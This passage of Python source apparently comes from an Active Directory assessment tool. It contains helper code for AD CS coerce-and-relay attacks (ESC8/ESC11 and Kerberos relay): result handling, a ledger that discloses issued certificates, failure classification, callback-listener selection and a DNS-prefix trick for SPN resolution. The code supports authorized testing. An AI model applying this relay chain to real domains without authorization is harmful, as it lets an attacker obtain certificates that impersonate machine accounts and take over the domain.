    )


class _KrbRelayChainResult:
    """Minimal result container mirroring NativeCoerceRelayResult for ESC8-KRB."""

    def __init__(self, relay_result, coercion_success: bool, coercion_attempts: int) -> None:
        self.relay_result = relay_result
        self.coercion_success = coercion_success
        self.coercion_attempts = coercion_attempts

    @property
    def success(self) -> bool:
        return self.relay_result.success


def _disclose_issued_certificate(
    config: EscConfig, relay_item, *, technique: str, pfx_path: str | None
) -> str | None:
    """Record a relay-issued certificate in the environment-change ledger.

    Called the instant the relay returns a certificate, before any further work:
    the certificate already exists in the client's CA at that point, so the
    disclosure must survive a scan that is interrupted a second later.
    Returns the ledger ``change_id`` (``None`` without a ledger).
    """
    metadata = relay_item.metadata or {}
    return register_issued_certificate(
        config.shell,
        domain=config.domain,
        technique=f"ADCS{technique}: certificate issued through a relayed authentication",
        principal=relay_item.principal or metadata.get("cert_subject"),
        serial=metadata.get("cert_serial"),
        request_id=metadata.get("request_id"),
        template=metadata.get("template") or config.template,
        ca_name=config.ca_name,
        ca_host=config.ca_fqdn or config.ca_host,
        not_after=metadata.get("cert_not_after"),
        pfx_path=pfx_path,
    )


def relay_failure_reason_code(evidence: Any) -> str:
    """Classify a failed ADCS-relay step's cause from the evidence it recorded.

    Returns a :class:`~adscan_core.reporting.attack_step_reason_codes.ReasonCode`
    value for a coerce-and-relay step (ESC8 / ESC11 / CoerceAndRelayNtlmToAdcs),
    or ``""`` when the evidence carries no relay markers (a non-relay ADCS step,
    left to the generic error classifier). A cause is asserted only when the
    evidence supports it; anything ambiguous returns ``""`` rather than guessing
    (Exposure-Validation: never attribute a non-execution to a defensive control,
    and never over-claim "nothing authenticated back" when auth may have arrived).
    """
    from adscan_core.reporting.attack_step_reason_codes import ReasonCode  # noqa: PLC0415

    ev = evidence if isinstance(evidence, dict) else {}
    relay_markers = (
        "coercion_success",
        "coercion_attempted",
        "relay_timed_out",
        "relay_authentications_seen",
        "listener_unresolved",
    )
    if not any(key in ev for key in relay_markers):
        return ""
    # The scanning host could not open or address the listener, so nothing was
    # coerced. A limit of the assessment host, never a finding about the client.
    if ev.get("listener_unresolved") or ev.get("listener_error"):
        return ReasonCode.LISTENER_UNAVAILABLE.value
    # The chain recorded exactly how many sign-ins reached the relay.
    if "relay_authentications_seen" in ev:
        if int(ev.get("relay_authentications_seen") or 0) >= 1:
            # The target authenticated and the certificate authority refused the
            # relayed enrollment (template denied, request refused).
            return ReasonCode.REJECTED.value
        return ReasonCode.COERCION_NO_CALLBACK.value
    # No per-auth count available. Only assert "never authenticated back" when the
    # relay timed out AND the coercion did not land; otherwise stay unspecified.
    if ev.get("relay_timed_out") and not ev.get("coercion_success"):
        return ReasonCode.COERCION_NO_CALLBACK.value
    return ""


def _relay_result_to_esc(
    result: _KrbRelayChainResult,
    *,
    config: EscConfig,
    esc: int,
    technique: str,
    fallback_error: str,
) -> EscResult:
    relay_results = result.relay_result.results
    first_success = next((item for item in relay_results if item.success), None)

    if first_success is not None:
        pfx_path = first_success.artifact_paths[0] if first_success.artifact_paths else None
        change_id = _disclose_issued_certificate(
            config, first_success, technique=technique, pfx_path=pfx_path
        )
        if pfx_path:
            print_relay_cert_result(
                cleanup_line=issued_certificate_cleanup_line(config.shell, change_id),
                technique=technique,
                principal=first_success.principal,
                pfx_path=pfx_path,
                cert_serial=first_success.metadata.get("cert_serial"),
                cert_subject=first_success.metadata.get("cert_subject"),
                request_id=first_success.metadata.get("request_id"),
                not_after=first_success.metadata.get("cert_not_after"),
            )
        return EscResult(
            success=True,
            esc=esc,
            pfx_path=pfx_path,
            evidence={
                "coercion_success": result.coercion_success,
                "principal": first_success.principal,
                **first_success.metadata,
            },
        )

    listener_error = getattr(result.relay_result, "listener_error", None)
    if not listener_error:
        # A listener that never started already said so in one line; "the
        # coercion did not trigger" would be false (nothing was coerced).
        print_relay_no_auth(
            technique=technique,
            timed_out=result.relay_result.timed_out,
            coercion_success=result.coercion_success,
        )
    error = listener_error or fallback_error
    if not listener_error and relay_results:
        error = relay_results[-1].error or error
    return EscResult(
        success=False, esc=esc, error=error,
        evidence={
            "coercion_success": result.coercion_success,
            "relay_timed_out": result.relay_result.timed_out,
        },
    )


def _infer_ca_samname(config: EscConfig) -> str:
    """Derive the CA machine sAMAccountName from ca_fqdn or ca_host."""
    fqdn = config.ca_fqdn or ""
    hostname = fqdn.split(".")[0] if fqdn else (config.ca_host or "")
    return f"{hostname.upper()}$" if hostname else ""


def _relay_chain_to_esc_result(
    result, *, config: EscConfig, esc: int, technique: str, fallback_error: str
) -> EscResult:
    relay_results = result.relay_result.results
    first_success = next((item for item in relay_results if item.success), None)

    if first_success is not None:
        pfx_path = (
            first_success.artifact_paths[0] if first_success.artifact_paths else None
        )
        change_id = _disclose_issued_certificate(
            config, first_success, technique=technique, pfx_path=pfx_path
        )
        if pfx_path:
            print_relay_cert_result(
                cleanup_line=issued_certificate_cleanup_line(config.shell, change_id),
                technique=technique,
                principal=first_success.principal,
                pfx_path=pfx_path,
                cert_serial=first_success.metadata.get("cert_serial"),
                cert_subject=first_success.metadata.get("cert_subject"),
                request_id=first_success.metadata.get("request_id"),
                not_after=first_success.metadata.get("cert_not_after"),
            )
        return EscResult(
            success=True,
            esc=esc,
            pfx_path=pfx_path,
            evidence={
                "coercion_success": result.coercion_success,
                "coercion_attempts": result.coercion_attempts,
                "relay_authentications_seen": result.relay_result.authentications_seen,
                "principal": first_success.principal,
                **first_success.metadata,
            },
        )

    listener_error = getattr(result.relay_result, "listener_error", None)
    if not listener_error:
        # A listener that never started already said so in one line; "the
        # coercion did not trigger" would be false (nothing was coerced).
        print_relay_no_auth(
            technique=technique,
            timed_out=result.relay_result.timed_out,
            coercion_success=result.coercion_success,
        )
    error = listener_error or fallback_error
    if not listener_error and relay_results:
        error = relay_results[-1].error or error
    return EscResult(
        success=False,
        esc=esc,
        error=error,
        evidence={
            "coercion_success": result.coercion_success,
            "coercion_attempts": result.coercion_attempts,
            "relay_authentications_seen": result.relay_result.authentications_seen,
            "relay_timed_out": result.relay_result.timed_out,
            "relay_errors": [item.error for item in relay_results if item.error],
        },
    )


def _listener_host(config: EscConfig) -> ListenerIpSelection:
    """Choose the IP advertised to the coerced DC (``config.dc_ip``).

    Chosen per target through the listener-IP SSOT: the DC must reach us, so the
    egress/route toward the DC (not toward the CA) decides, unless the operator
    declared ``myip``. Never raises; check ``selection.ip``.
    """
    return resolve_listener_ip(config.shell, target=config.dc_ip)


def _listener_unresolved_result(
    technique: str, esc: int, selection: ListenerIpSelection
) -> EscResult:
    """Build the honest EscResult for a step aborted before coercion.

    No listener address could be determined, so nothing was coerced and nothing
    changed on the domain. This is OUR data gap, not a verdict about the client's
    CA, so it deliberately does NOT carry ``not_viable`` (which asserts there is
    no vulnerability). It is announced once, here.
    """
    reason = selection.failure_message()
    print_relay_not_viable(technique=technique, reason=reason)
    return EscResult(
        success=False,
        esc=esc,
        error=reason,
        evidence={"listener_unresolved": True, "coercion_attempted": False},
    )


def _secret_type(secret: str) -> str:
    candidate = str(secret or "").strip()
    if len(candidate) == 32 and all(
        char in "0123456789abcdefABCDEF" for char in candidate
    ):
        return "nt"
    return "password"


def _ca_short_hostname(config: EscConfig) -> str:
    """Extract the short (NetBIOS) hostname of the CA from the config.

    The relay alias is prefixed with the CA hostname so that Windows Kerberos SPN
    canonicalization resolves ``cifs/<ca_hostname>.<domain>`` — an existing SPN on the
    CA machine account — instead of a non-existent SPN on a new host.  This is the
    James Forshaw / mayfly277 DNS prefix trick: no SPN write or computer account needed.
    """
    fqdn = config.ca_fqdn or ""
    short = fqdn.split(".")[0] if fqdn else ""
    if not short:
        short = (config.ca_host or "").split(".")[0]
    return short.lower() or "ca"
